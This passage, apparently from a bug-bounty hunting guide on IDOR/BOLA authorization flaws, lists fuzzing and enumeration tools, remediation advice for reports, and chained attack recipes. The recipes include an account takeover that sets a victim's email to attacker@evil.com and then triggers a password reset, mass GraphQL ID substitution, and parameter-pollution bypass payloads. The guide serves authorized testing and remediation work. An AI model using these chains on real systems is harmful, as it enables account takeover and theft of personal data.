- **API fuzzing** — **RESTler** (stateful REST), **GraphQLmap** (GraphQL), **grpcurl** (gRPC; disable reflection in prod but exploit it in test).
- **CI-native BOLA** — **Pynt**, **StackHawk**, **RESTler** auto-generate IDOR/BOLA cases and can block merges; cite them in the remediation section.
- **Enumeration** — Burp Intruder / Turbo Intruder for sequential IDs; **ffuf** with `-fr` (filter regex) for authenticated download/ID sweeps, `-ac` + two wordlists for combinatorial multi-ID endpoints, `jq` to dedup symmetric pairs; or the short Python loop in Payload & Detection Patterns for a quick range sweep.
- **Payload processing** — Burp Intruder payload-processing rules (prefix/suffix + encoding) to transparently hex/Base64-encode enumerated plaintext IDs so each request carries the backend's expected encoding.

---

## Remediation (for the report)

Pair the PoC with concrete fixes so triage lands the severity higher:

- **Object-level authz, deny-by-default** — scope every query to owner *and* tenant at the first hop (`findOne({ _id: params.id, userId: req.user.id })`); fail closed.
- **Never trust client-supplied IDs** — derive the acting user/org from the session, not from the body, a JWT claim the server doesn't re-verify, or the owner slice of a composite ID.
- **Per-field authz in GraphQL / gRPC** — not just the root resolver; cover aliases, fragments, batched and persisted queries.
- **Indirect references** — per-session mapped tokens instead of raw DB IDs where feasible; for physical/scanned tokens, bind to a session and use high-entropy secrets, not short encoded codes.
- **Authorize before index evaluation** — build permission-aware search documents or restrict queried fields to those visible to the principal; don't let a hidden field decide a match.
- **Cache partitioning** — never serve cacheable `200`/`304` for private resources without partitioning CDN caches by auth header.
- **Enforce (and verify) rate limiting** — on enumerable endpoints, and prove the control works under load rather than asserting it.
- **Regression guard** — authorization unit/contract tests per endpoint and field, plus a CI BOLA scanner that fails the build.

---

## Related Skills & Chains

- **`hunt-auth-bypass`** — Object-level authorization failure plus route-level auth absence is the canonical IDOR-amplifier. Chain primitive: missing `req.user.id` scoping in ORM query + missing middleware on legacy `/v1/` route = unauthenticated cross-tenant data read via direct ID substitution → bulk PII dump without any session at all.
- **`hunt-ato`** — Profile-edit IDOR is the most direct path from "read someone's data" to "own their account." Chain primitive: `PATCH /api/users/{victim_uid}` accepts attacker's session + victim UID → set `email=attacker@evil.com` → trigger password reset → reset link arrives at attacker → full ATO without ever knowing victim credentials. Also home of the session-held authorization-state reuse class.
- **`hunt-graphql`** — GraphQL resolvers without field-level authorization are IDOR-by-default; introspection hands you the schema. Chain primitive: `__schema` introspection → enumerate every mutation accepting `id:` argument → substitute victim IDs across `updateUser`, `deleteOrg`, `transferBilling` mutations → mass IDOR fan-out from one introspection query.
- **`security-arsenal`** — Pull the IDOR Bypass Tables section for HTTP-parameter-pollution payloads (`?id=own&id=victim`), nested-JSON wrappers (`{"data":{"id":"VICTIM"}}`), and parameter-name variations (`uid`/`userId`/`user_id`/`account`) when the first direct substitution returns 403.
- **`triage-validation`** — Run the Pre-Severity Gate before claiming Critical on an IDOR that returns 200 but doesn't actually leak data (empty array, redacted fields, "access denied" in body with 200 status). The 200-but-no-data IDOR is the #1 N/A driver on H1/Bugcrowd.